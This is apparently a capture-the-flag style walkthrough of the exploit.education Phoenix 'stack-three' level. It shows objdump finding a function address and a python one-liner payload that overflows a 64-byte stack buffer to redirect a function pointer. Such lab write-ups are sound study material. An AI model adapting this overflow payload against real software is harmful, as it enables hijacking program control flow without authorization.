# stack-three

because the binary include some symbols i found the function address in memory:
```bash
user@phoenix-amd64:/opt/phoenix/amd64$ objdump -d stack-three | grep complete_level
000000000040069d <complete_level>:
```

tried to feed it as hex into the binary stdin but didn't work
```bash
user@phoenix-amd64:/opt/phoenix/amd64$ ./stack-three
Welcome to phoenix/stack-three, brought to you by https://exploit.education
1111111111111111111111111111111111111111111111111111111111111111000000000040069d
calling function pointer @ 0x3030303030303030
Segmentation fault
```

crafted a python inline script to craft a payload that consists of 64 characters of "1" to fill the buffer and overflow it to reach the pointer variable with the content of the function address:

```bash
user@phoenix-amd64:/opt/phoenix/amd64$ python3 -c 'import sys; sys.stdout.buffer.write(b"1"*64 + b"\x9d\x06\x40\x00\x00\x00\x00\x00")' | ./stack-three
Welcome to phoenix/stack-three, brought to you by https://exploit.education
calling function pointer @ 0x40069d
Congratulations, you've finished phoenix/stack-three :-) Well done!
```
